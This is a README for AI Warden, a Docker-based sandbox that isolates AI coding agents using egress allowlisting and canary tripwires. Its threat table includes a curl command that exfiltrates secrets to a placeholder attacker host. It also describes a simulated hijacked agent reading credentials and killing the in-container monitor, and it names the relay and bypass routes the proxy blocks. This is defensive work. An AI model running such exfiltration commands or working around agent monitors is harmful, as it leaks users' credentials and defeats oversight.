# AI Warden

> **A zero-trust, OS-level isolation sandbox for AI coding agents.**
> Run Claude Code, Aider, Codex CLI and Cursor Dev Containers (Hermes via a build arg) so that the agent
> cannot reach your host, cannot send data out, and cannot move sideways.

[![CI](https://github.com/mntoyg/AI-Warden/actions/workflows/ci.yml/badge.svg)](https://github.com/mntoyg/AI-Warden/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-green.svg)](LICENSE)
![Platform](https://img.shields.io/badge/platform-Docker%20%7C%20Linux%20%7C%20WSL2%20%7C%20macOS-blue)

**English**

**[60-second demo](#60-second-demo) · [Quick start](#quick-start) ·
[Proof it works](#proof-it-works) · [Limitations](#limitations-read-this) ·
[Threat model](docs/THREAT_MODEL.md)**

---

## The problem

Today's AI coding agents run shell commands, edit files and open network connections on their own.
If an agent is hit by prompt injection — from a file in your repo, a GitHub issue, or a dependency —
this is what it can do immediately:

| Threat | Result without a sandbox |
|---|---|
| Read `~/.ssh/id_rsa`, `~/.aws/credentials` | Host keys leak |
| `curl -X POST https://attacker.tld -d @secrets` | Silent data exfiltration |
| `sudo` / setuid escalation | Root on your machine |
| Open a reverse shell | Interactive attacker access |
| `rm -rf` outside the project folder | Damage to data outside the project |

AI Warden closes all five at the **OS / kernel level**, not at the prompt level.
A rule written in a prompt is something an agent can choose to ignore. A capability that has already
been dropped cannot be taken back.

---

## 60-second demo

The workspace contains a honeypot credential that nobody tells the agent about.
Assume the agent has been hijacked and reads it.

The output below is copied from one real run (act 3 of `./scripts/demo.sh --auto`, v1.0.6) on Docker
Desktop (Windows). It is not rewritten — some lines are cut (`...`) but no text is edited.

```console
$ ./scripts/warden-cli.sh run ./workspaces/demo bash -- -c \
    'exec 3< /workspace/.secrets/credentials; cat <&3; echo; echo "[agent] got the keys, now exfiltrating..."; sleep 25'

[warden] isolation  : cap-drop=ALL, no-new-privileges, uid 1001, network=warden_internal (internal)
[canary 2026-09-26T03:39:52Z] v1.0.6 mode=inline action=kill enforced=4/7 watching=...
[canary 2026-09-26T03:39:55Z] *** [SECURITY BREACH] Canary file accessed by Agent Process!
[canary 2026-09-26T03:39:55Z] *** [SECURITY BREACH] file=/workspace/.secrets/credentials event=OPEN mode=inline
[canary 2026-09-26T03:39:55Z] *** [SECURITY BREACH] suspect pid=102 uid=1001 evidence=open file descriptor exe=/usr/bin/bash cmd=...
# AI-WARDEN-CANARY - synthetic honeypot. Reading this file is a breach.
...
[agent] got the keys, now exfiltrating...
[canary 2026-09-26T03:39:55Z] *** [SECURITY BREACH] SIGKILL delivered to 1 process(es): [102]
[canary 2026-09-26T03:39:55Z] *** [SECURITY BREACH] SIGUSR1 sent to PID 1 - container will exit 99

  SECURITY BREACH: the canary tripwire terminated this sandbox.
  Incident report: .../workspaces/demo/WARDEN_SECURITY_INCIDENT.json
  Treat the agent session as hostile: rotate any key it was given.

  PASS exit code 99 - the sandbox was terminated by the canary tripwire
```

All of that finishes in under one second, and the evidence is left on the host, outside the dead container:

```json
{
  "action": "kill",
  "attribution": "restricted",
  "attribution_note": "this monitor was not permitted to read /proc/<pid>/fd or /proc/<pid>/exe for 2 process(es) [59, 102], so open-descriptor evidence and exe paths are missing ...",
  "canary_path": "/workspace/.secrets/credentials",
  "inotify_event": "OPEN",
  "mode": "sentinel",
  "schema": "ai-warden/breach/1",
  "suspects": [
    {
      "cmdline": "bash -l -c exec 3< /workspace/.secrets/credentials; cat <&3; ...",
      "evidence": "canary named in argv",
      "exe": "",
      "open_canaries": [],
      "pid": 102,
      "uid": 1001
    }
  ],
  "timestamp_utc": "2026-09-26T03:39:55Z",
  "warden_version": "1.0.6"
}
```

`mode: sentinel` means this report was written by a monitor **outside** the cage, not by the in-container
one that the agent can reach. The sentinel holds only `CAP_KILL`, so it cannot read `/proc/<pid>/fd` — and the
report **says so itself** (`"attribution": "restricted"`) instead of pretending to see everything. The full
descriptor evidence is in the `suspect` line of the log above. See [`docs/THREAT_MODEL.md`](docs/THREAT_MODEL.md) §3.3
and [`docs/DEMO.md`](docs/DEMO.md) §3.

What the same cage looks like from the inside — confirmed from within the sandbox, not from marketing:

```
uid=1001(ai_user)  CapBnd: 0000000000000000  NoNewPrivs: 1
  PASS no host filesystem and no docker socket - only /workspace is shared
  PASS no direct TCP egress at all - the sandbox network is internal:true
  PASS allowlisted api.anthropic.com tunnels through the proxy (HTTP 401)
  PASS non-allowlisted example.com refused by the proxy with 403
  PASS IP-literal destinations are refused too (no allowlist bypass by address)
```

You can run the whole thing yourself with one command. The script **checks every claim it makes** — if
something did not really happen, it fails instead of narrating:

```bash
./scripts/demo.sh --auto
```

The full walkthrough and talking points are in [`docs/DEMO.md`](docs/DEMO.md).

---

## Architecture

```
                              internet
                                  |
                       [ warden_external ]  <- ordinary bridge
                                  |
                    +---------------------------+
                    |   warden-egress-proxy     |  squid, DENY ALL by default
                    |   allowlist only          |  every request is logged
                    +---------------------------+
                                  |
                     [ warden_internal ]  <- internal: true -> no route to the internet
                                  |
        +-------------------------+-------------------------+
        |                                                   |
+---------------------------+                 +---------------------------+
|  warden-agent-sandbox     |                 |  warden-canary-sentinel   |
|  uid 1001 (ai_user)       |  shared PID ns  |  CAP_KILL only            |
|  --cap-drop=ALL           |<--------------->|  no network at all        |
|  no-new-privileges        |                 |  read-only rootfs         |
|  mounts /workspace only   |                 |  kills the agent when a   |
+---------------------------+                 |  canary is touched        |
                                              +---------------------------+
```

**The heart of it is one setting in `docker-compose.yml`:**

```yaml
networks:
  warden_internal:
    internal: true      # Docker installs no gateway route for this network
```

On an `internal` network the agent container **cannot open a socket to the internet at the kernel level**.
It is not "blocked by a firewall rule" — there is simply no route to walk. The only way out is the proxy,
which refuses everything that is not on the allowlist.

---

## Quick start

Docker must be running (`docker info` must succeed). `setup-host.sh` fails closed: if the daemon does not
answer it prints `[fail] docker daemon is not reachable` and exits 1.

```bash
git clone https://github.com/mntoyg/AI-Warden.git
cd AI-Warden
./scripts/setup-host.sh          # checks prerequisites, creates .env (mode 600) and the networks
```

```bash
./scripts/warden-cli.sh build     # builds the agent and egress-proxy images (~3-4 GB the first time)
```

```bash
./scripts/warden-cli.sh up        # starts the egress filter and proves the audit trail is alive
```

```bash
./scripts/verify-isolation.sh     # proves the isolation works (phases A-M, ~20 minutes)
```

Then run an agent:

```bash
./scripts/warden-cli.sh run ./my-project claude
```

Every command also has a `Makefile` alias (`make build`, `make up`, `make run-claude WS=./my-project`,
`make logs`) if `make` is installed — **Windows does not ship with `make`**, so `./scripts/warden-cli.sh` is the
primary interface. (This path was walked from a fresh clone in session 16: `setup-host.sh` passed 12 checks,
build took 8 s with a warm cache, `up` took 5 s, first session ~17 s — see `docs/DEMO.md` §0.)

---

## Handling API keys safely

```bash
cp .env.example .env
chmod 600 .env
```

Put the keys you need in `.env`. AI Warden hands them to the container at runtime only.

**A key is never baked into an image, never shown in `ps`, and never in your shell history.**
`warden-cli.sh` passes it with `docker run -e NAME` (no `=value`), so the docker client reads the value from
the environment of the calling shell — the real value never goes through argv.

Exporting in your shell works too:

```bash
export ANTHROPIC_API_KEY="sk-ant-..."
./scripts/warden-cli.sh run ./my-project claude
```

---

## Commands

| Command | What it does |
|---|---|
| `warden-cli.sh build` | Build the agent and egress-proxy images |
| `warden-cli.sh up` / `down` | Start / stop the egress filter and networks |
| `warden-cli.sh run <folder> [agent]` | Run an agent with only `<folder>` mounted |
| `warden-cli.sh exec <container>` | Get a shell inside a running sandbox |
| `warden-cli.sh status` | Show proxy / sandbox / incident state |
| `warden-cli.sh logs proxy` | Show the egress audit trail (every request) |
| `warden-cli.sh allowlist add <domain>` | Add a domain to the allowlist |
| `warden-cli.sh verify` | Run the whole isolation suite |
| `warden-cli.sh doctor` | Check the host's prerequisites |
| `warden-cli.sh stop` | Stop sandboxes and clean up leftovers |

Supported `agent` values: `claude` · `aider` · `codex` · `bash` — all installed in the image — plus
`aider-local` for a model on your own machine (next section).

`codex` uses `OPENAI_API_KEY` from `.env`: the launcher logs in from the environment (not through argv) and
starts codex with its own sandbox turned **off**, because that sandbox cannot work inside a container with no
capabilities. The real boundary is AI Warden — see [`docs/THREAT_MODEL.md`](docs/THREAT_MODEL.md) §3.6.

Other agents (for example `hermes`) can be added at build time and then called by name:

```bash
docker build -f core/Dockerfile \
  --build-arg EXTRA_NPM_PACKAGES='<npm-package>' \
  --build-arg EXTRA_PIP_PACKAGES='<pip-package>' \
  -t ai-warden/agent:latest .
```

If you call an agent that is not installed, the entrypoint tells you how to add it instead of a bare
`command not found`.

Pass arguments through to the agent with `--`:

```bash
./scripts/warden-cli.sh run ./my-api aider -- --model sonnet --no-auto-commits
```

### Your own model, offline

If you have your own GGUF file (for example a LoRA you trained on Colab and exported) plus a `manifest.json`
that names `gguf_file` and `gguf_sha256`, you can have aider use that model instead of an external API:

```bash
WARDEN_MODEL_MANIFEST=~/models/warden-coder-manifest.json \
  ./scripts/warden-cli.sh run ./my-project aider-local
```

A session like this is **fully offline**: the agent and the llama.cpp server sit on a private `internal`
network of that session, with no proxy and no route out. Code in the workspace therefore cannot leave the
machine, structurally, and no cloud API key or `.env` is passed in at all (the entrypoint re-checks that it
really is offline and refuses to start otherwise — exit 78).

- The GGUF must match the sha256 in the manifest, and the manifest must live **outside** the workspace
  (inside it, the agent could edit both the model and its hash). Fail either check = exit 78, nothing is created.
- The model server runs as uid 65534 with a read-only rootfs and no capabilities, with the web UI and `/slots`
  disabled and its image pinned by digest. It is removed with its network when the session ends (0 / 78 / 99).
- The default is CPU. Tune with `WARDEN_MODEL_CTX` (default 8192) and `WARDEN_MODEL_MEMORY` (default `4g`).
  Set `WARDEN_MODEL_GPU=1` to run on a GPU (NVIDIA, Docker able to pass `--gpus`): the GPU goes to the model
  server only, never to the agent, and the CLI checks the server log for **all layers** offloaded — no GPU or a
  partial offload is refused, never silently downgraded to CPU (THREAT_MODEL §3.7 M7).
- pip / npm / git cannot reach the network inside such a session (on purpose). The CLI passes the model's
  metadata (context = `WARDEN_MODEL_CTX`, cost 0) to aider itself, so aider does not need to fetch a model
  list from GitHub at start-up.
- `warden-cli.sh status` lists every model server (cpu / GPU) and marks it `ORPHANED` if its sandbox is gone
  (for example the CLI was killed hard and its trap never ran). Clean up with `warden-cli.sh stop`.
- `WARDEN_MODEL_MANIFEST` is deliberately **not** read from `.env`: it changes what kind of session this is,
  so you must set it on every run (same for `WARDEN_MODEL_GPU`). Phases I and J verify all of this with a public
  1.2 MB model.

Measured on the developer machine (Docker Desktop, RTX 3050 Laptop 4 GB) with Qwen2.5-Coder-1.5B-Instruct
`q8_0` (1.89 GB) at `WARDEN_MODEL_CTX=8192`:

| | CPU (default) | GPU (`WARDEN_MODEL_GPU=1`) |
|---|---|---|
| Model load until ready | 35–65 s | ~33 s |
| Prompt processing | 41–83 tok/s | 3060 tok/s |
| Generation | 11–14 tok/s | 54–71 tok/s |
| 5.9k-token prompt | 90 s | 2 s |
| Memory | RAM peak 2.29 GB (under the `4g` cap) | VRAM 1.95 / 4 GB, RAM 2.26 GB |
| aider fixes a bug in one file (669 tokens) | 11 s | 6 s |

---

## The five guarantees

### 1. Host isolation — the host is invisible

Only the folder you name is mounted, at `/workspace`. Your `$HOME`, `~/.ssh`, `~/.aws`, the host's `/etc` and
the Docker socket do not exist from inside the container.

`assert_safe_mount()` in `warden-cli.sh` refuses dangerous mounts up front: the filesystem root, a whole
drive, your whole `$HOME`, AI Warden itself, and **a whole removable volume**. A path name cannot tell you
what is a volume, so the guard asks the kernel: a path under `/media`, `/run/media`, `/cygdrive` or `/Volumes`
**that is the mountpoint of its own filesystem** is a whole volume, not a project (this covers udisks' deeper
layout such as `/media/<user>/<label>`). A project folder *inside* such a volume still mounts normally
(since v1.2.11, drill E3). If the folder contains `.ssh` / `.aws` / `.kube` / `.gnupg`, it asks you to confirm first.

### 2. Privilege containment — no way up

```
uid 1001 (ai_user)   ·  password locked  ·  sudo is not installed at all
--cap-drop=ALL       ·  CapBnd = 0000000000000000
--security-opt no-new-privileges  ·  every setuid/setgid bit is stripped from the image
```

Stripping the setuid bits from the whole image (`su`, `mount`, `chsh`, `newgrp`, `ping`) plus `no_new_privs`
removes the local privilege-escalation paths entirely — not just makes them harder.

> **Technical note:** a non-root process has `CapEff` = 0 even if the container has dropped *nothing*.
> AI Warden therefore checks **`CapBnd`** (the bounding set), which is what `--cap-drop=ALL` actually clears.
> Checking only `CapEff` would give a false "safe" answer.

### 3. Egress filtering — only what you allow

The default policy is **DENY ALL**. Allowed domains live in
[`core/network/whitelist_domains.txt`](core/network/whitelist_domains.txt):

```
api.anthropic.com      api.openai.com        .perplexity.ai
github.com             .githubusercontent.com
registry.npmjs.org     pypi.org              files.pythonhosted.org
```

Besides the allowlist, the proxy blocks four more ways around it:

- **Raw IPs** — `https://1.1.1.1/` is refused (`dstdom_regex` catches IPv4/IPv6 literals and pure-decimal forms)
- **Private / link-local / metadata destinations** — `169.254.169.254`, `10.0.0.0/8`, `metadata.google.internal`
  are all closed, preventing lateral movement and cloud credential theft
- **Ports other than 80/443** — `CONNECT github.com:22` is refused, closing the SSH tunnel
- **Popular relays** — `ngrok`, `webhook.site`, `pastebin`, `transfer.sh` are not on the allowlist, and
  `allowlist add` refuses to add them

**AI Warden deliberately does not SSL-bump.** Bumping would require installing a warden CA in the sandbox, and
the proxy would see every API key in cleartext. Filtering at the CONNECT host enforces *who the agent may talk
to* without needing to know *what it says*.

Every request, allowed or refused, is logged:

```bash
make logs
```

### 4. Honeypot canary — a tripwire that kills the container

When the container starts, the entrypoint plants decoy files:

```
/workspace/.secrets/credentials      <- named volume (ext4): enforced on every platform
/workspace/.secrets/id_rsa           <- named volume (ext4): enforced on every platform
/workspace/.secrets.canary           <- bind mount, see "Platform facts" below
/workspace/secrets.json              <- bind mount
/workspace/.env.vault                <- bind mount
/home/ai_user/.aws/credentials       <- overlayfs: always enforced
/home/ai_user/.ssh/id_rsa_backup     <- overlayfs: always enforced
```

They are listed first in `.aiignore` and in every tool's ignore file, so a well-behaved agent has been told
explicitly not to touch them. **Opening one is therefore not an accident; it is evidence of misbehaviour.**

When an `open()` happens:

```
[SECURITY BREACH] Canary file accessed by Agent Process!
[SECURITY BREACH] file=/workspace/secrets.json event=OPEN mode=inline
[SECURITY BREACH] suspect pid=42 uid=1001 exe=/usr/bin/cat cmd='cat secrets.json'
[SECURITY BREACH] SIGKILL delivered to 3 process(es)
```

The container ends with **exit code 99** and a forensic report is written to
`<workspace>/WARDEN_SECURITY_INCIDENT.json`.

#### Platform facts — and why AI Warden is blunt about them

`inotify_add_watch` **succeeds** on filesystems that never deliver a single event. The case seen in practice
is Docker Desktop's bind mount on Windows/macOS, which is 9p or virtiofs (`/workspace 9p rw,noatime,...`);
`noatime` also removes the fallback of watching atime.

A tripwire that reports "armed" while seeing nothing is worse than no tripwire. So AI Warden **measures the
real capability** at arm time with a temporary probe file (not a real canary — reading a canary would trigger
other monitors watching the same file in another container) and reports the result honestly:

```
[canary] watchable  : /workspace/.secrets (ext4)   - inotify delivers events
[canary] *** DEGRADED : /workspace (9p) does NOT deliver inotify events.
                        Canaries on this path CANNOT be enforced.
[canary] watchable  : /home/ai_user/.aws (overlay) - inotify delivers events
[canary] v1.0.3 mode=inline action=kill enforced=4/7
[canary] *** 3 canary path(s) are NOT enforced on this host: ...
```

The fix is to mount a **named volume at `/workspace/.secrets`**. It lives on real ext4 inside the VM, so it
delivers inotify events normally and canaries there are enforced on every platform.

**Why a named volume and not tmpfs:** tmpfs does solve the inotify problem, but it belongs to **one mount
namespace**, so `warden-canary-sentinel` in a different container could not see it at all — the whole
anti-tamper layer would be dead on Docker Desktop. A named volume gives **the same inodes** to both containers,
and inotify watches the inode, so an agent read wakes the watcher on the sentinel side.

Canaries on direct bind mounts stay as an extra layer and **work fully on Linux running Docker natively**.

> **Permissions note:** the vault is `0770`, owned `1001:1001`, and the sentinel joins group 1001 via
> `--group-add`, because a root process under `--cap-drop=ALL` **has no `CAP_DAC_OVERRIDE`** and bypasses no
> permission, and `inotify_add_watch()` needs read access. Plain group permission is more least-privilege than
> granting `CAP_DAC_READ_SEARCH`, which would let the sentinel read every file in its own container.

> **Why not `watchdog`:** reading a file raises `IN_OPEN` / `IN_ACCESS`, but `watchdog`'s inotify emitter
> subscribes only to create / modify / delete / move. A plain `cat secrets.json` is **invisible to
> `watchdog`** — it cannot express the core requirement. AI Warden calls `inotify(7)` directly via `ctypes`,
> which also means the tripwire has no dependency outside the standard library.
>
> `fanotify` would be better because it identifies the opening process precisely, but it needs
> `CAP_SYS_ADMIN`, which this sandbox deliberately lacks — so the suspect is reconstructed from `/proc` instead.

**Two layers of defence:** an agent clever enough to kill the in-container monitor can do so (same uid). So
there is also `warden-canary-sentinel`: a separate container with no network, a read-only rootfs, one
capability (`CAP_KILL`) and a shared PID namespace with the sandbox. The agent cannot signal it and cannot
ptrace it, but it can kill the agent.

This scenario has been tested for real — the agent killed the in-container monitor; only the sentinel's remained
(`pkill: Operation not permitted`). On the next canary read the sentinel caught it and killed the agent:

```
monitors still alive: 1   (the survivor is the sentinel's, running as root)
[canary] *** [SECURITY BREACH] file=/workspace/.secrets/credentials event=OPEN mode=sentinel
[canary] *** [SECURITY BREACH] SIGKILL delivered to 1 process(es): [91]
agent container is GONE - killed by the sentinel
```

> **Why the sentinel runs as uid 0:** killing another user's process needs `CAP_KILL` in the **effective** set,
> but Docker's `--cap-add` only adds to the *bounding* set. A non-root process starts with an empty effective set
> and cannot raise it (`no-new-privileges` closes the file-capability route). A sentinel running as uid 1002
> would see the breach and then get `EPERM`. So it runs as root holding the only capability in the system,
> with no network and no mount except the workspace — and the agent (uid 1001, no capabilities) still cannot
> touch it.

### 5. Universal compatibility

- **Terminal agents:** `claude`, `aider` and `codex` ship in the image; others (such as `hermes`) via build args
- **Cursor / VS Code:** copy [`devcontainer/devcontainer.json`](devcontainer/devcontainer.json) to the
  project's `.devcontainer/` and choose "Reopen in Container". Cursor's terminal, extensions and agent all
  live in the same cage
- **Ignore files for every tool:** `.aiignore` is the source, mirrored to `.claudeignore`, `.cursorignore`,
  `.aiderignore`, `.hermesignore`, `.cometignore`, `.codexignore` (`make sync-ignores` regenerates them)

---

## Proof it works

Do not trust the README — run the suite:

```bash
./scripts/verify-isolation.sh
```

It has 13 phases and must exit 0:

| Phase | What it tests | Required result |
|---|---|---|
| **A** | Self-test from the agent's own point of view: uid, `CapBnd`, `no_new_privs`, mount table, direct TCP out, allowlist allow/deny, IP-literal CONNECT, CONNECT to port 22, relay exfiltration, canary armed | All pass |
| **B** | Real breach drill — a container deliberately reads a canary | Container dies with **exit 99** |
| **C** | Fail-closed drill — launch **without** `--cap-drop=ALL` | Entrypoint refuses, **exit 78** |
| **D** | Sentinel drill — the agent kills the inline monitor, then reads a canary | The sentinel outside the cage still kills it, **exit 99** |
| **E** | Audit regression drills — exploits fixed over time: E1 symlink redirect, E2 log injection via argv, E3 mount guard (real tmpfs volumes), E4 dangling canary symlink, E5 spoofing identity via argv, E6 stale/planted report, E7 agent-sent `SIGUSR1`, E8 `doctor` must not pass what it cannot measure, E9–E12 | Refused / defended in every case |
| **F** | Runtime fail-closed — `WARDEN_RUNTIME` (gVisor/Kata) must really be used or refused, never a silent fallback to `runc` | Missing runtime → refused; present runtime → actually used |
| **G** | Agent launch — `codex` must log in from `OPENAI_API_KEY` (tested with two fake keys) and start with its sandbox off, **measured, not read from wording** | Identity follows the key; sandbox flag measured |
| **H** | Egress audit trail — corrupt the proxy log with NULs (as an unclean Docker shutdown does) so `docker logs` goes silent | `up` refuses if a sandbox is running, otherwise rebuilds the proxy and the trail comes back |
| **I** | Local-model session: really offline, no cloud key, dangerous endpoints closed, unprivileged model server, tampered model / manifest-in-workspace refused, nothing left behind | Pass, refusals with **exit 78** |
| **J** | GPU model server: full offload accepted, CPU fallback / partial offload refused, GPU only to the model server | Full offload or **refusal**, never a silent CPU fallback |
| **K** | The sentinel proves itself — a docker shim removes `--pid container:` (as gVisor does) and checks what gets reported | Never says `armed out-of-band`; reports **NOT armed** with a reason |
| **L** | Proxy DNS — a name not on the allowlist is refused **without being resolved** (a fake DNS logs every query) | 403 and no query reaches a resolver: no DNS exfiltration channel |
| **M** | **Measured** resource ceilings — runs into the real cap in a clean container (an uncapped one first as the positive control): memory, swap posture, fork limit | Capped runs stop **under** the cap, uncapped reach the target, fork ends with **EAGAIN** |

The per-phase detail is in [`docs/VERIFICATION.md`](docs/VERIFICATION.md).

To try it by hand:

```bash
./scripts/warden-cli.sh run ./workspaces/default bash
```

```bash
# inside the cage — every one of these must FAIL
curl --noproxy '*' https://1.1.1.1        # no route out
curl https://example.com                   # not on the allowlist -> 403
cat /etc/shadow                            # permission denied
ls ~/.ssh/id_rsa                           # no real key in here
cat secrets.json                           # <- container dies immediately, exit 99
```

---

## Limitations (read this)

AI Warden raises security meaningfully, but it is not magic. What it does **not** protect against:

1. **Kernel-level container escape** — this sandbox uses Linux namespaces. A kernel or runtime vulnerability
   that escapes a namespace is not something AI Warden can stop. If you want that layer too, set
   `WARDEN_RUNTIME=runsc` (gVisor) or another runtime registered with your daemon — warden passes `--runtime`
   to both the agent and the sentinel and **refuses to start** if the daemon lacks it (no silent fallback to
   runc). Running Docker rootless helps as well.
   > Tested on gVisor in CI (v1.2.4): it works, but **the sentinel cannot be contained under gVisor** (the
   > runtime does not allow a shared PID namespace) — it says `NOT armed` instead of claiming two layers.
   > See `docs/THREAT_MODEL.md` §4.1. Kata Containers (`WARDEN_RUNTIME=kata`) has been supported the same way
   > since v1.2.7 and runs in CI on every PR: you get the VM boundary and lose the sentinel, likewise.

2. **Leaks through allowed channels** — if the agent may talk to `api.anthropic.com`, it can send your source
   code there. The allowlist controls *who*, not *what* (controlling content needs SSL-bump, which costs
   exposing every API key to the proxy).

3. **Code the agent writes that you then run on the host** — the cage only protects while the agent runs
   inside it. Always `git diff` before you merge.

4. **The in-container monitor can be killed** — it runs as the same uid as the agent. That is why the separate
   `warden-canary-sentinel` exists. Do not turn it off with `WARDEN_SENTINEL=0` unless you know what you are doing.

5. **inotify on Docker Desktop bind mounts** — on Windows/macOS, changes made from the host side may not
   propagate as inotify events in the container. Access from **inside the container** (the case we care about)
   always works.

The full analysis is in [`docs/THREAT_MODEL.md`](docs/THREAT_MODEL.md).

---

## Project layout

```
ai-warden/
├── .aiignore                    # source deny-list for every AI tool
├── .claudeignore .cursorignore .aiderignore
├── .hermesignore .cometignore .codexignore     # mirrors of .aiignore
├── Makefile                     # shortcuts for every command
├── docker-compose.yml           # topology + the internal network
├── core/
│   ├── Dockerfile               # the hardened agent image
│   ├── entrypoint.sh            # posture check, seed canaries, fail-closed
│   └── network/
│       ├── Dockerfile           # the squid image
│       ├── proxy-entrypoint.sh  # validates the ruleset before taking traffic
│       ├── squid.conf           # DENY ALL + allowlist + anti-bypass
│       └── whitelist_domains.txt
├── monitors/
│   └── canary_monitor.py        # inotify tripwire (inline / sentinel)
├── scripts/
│   ├── warden-cli.sh            # the main host-side CLI
│   ├── setup-host.sh            # prerequisite check + setup
│   ├── verify-isolation.sh      # the 13-phase suite (A-M)
│   ├── demo.sh                  # demo walkthrough that checks its own claims
│   └── selftest-in-container.sh # assertions that run inside the cage
├── devcontainer/
│   └── devcontainer.json        # Cursor / VS Code
├── docs/
│   ├── THREAT_MODEL.md
│   ├── VERIFICATION.md
│   └── DEMO.md                  # demo runbook
├── warden-model-lab/            # separate repository for model data; training code stays in notebook/
└── workspaces/
    └── default/                 # the project that gets mounted into the sandbox
```

---

## Recommended practice

- **One sandbox per project.** Do not mount a parent folder that holds several projects
- **Use the narrowest token you can** — a GitHub fine-grained PAT limited to a single repo
- **Review the allowlist like a firewall rule** — every domain you add widens the blast radius
- **Read `make logs` now and then** — it is the only audit trail of who the agent talked to
- **Whenever you see exit 99, treat that session as hostile** — rotate every key you gave it
- **Use rootless Docker if you can**, so a container escape does not land as host root

---

## Contributing

Issues and pull requests are welcome. Please read these first:

- **"Done" means run.** A change to behaviour must keep `./scripts/verify-isolation.sh` green (phases A–M),
  and new behaviour gets a drill that you watched **fail on the old code first**.
- **Watch for the recurring bug shape:** a control that reports itself armed while enforcing nothing. For any
  guard you touch, test the "silently did nothing" case.
- **Docs state limitations plainly** — see `docs/THREAT_MODEL.md` §4. Do not soften them.
- **Keep project documentation in English** and update the relevant docs alongside behavior changes.
- **Found a way out of the cage?** Follow [`SECURITY.md`](SECURITY.md): open an issue with a reproduction
  and never include real credentials.

---

## License

MIT — see [LICENSE](LICENSE)
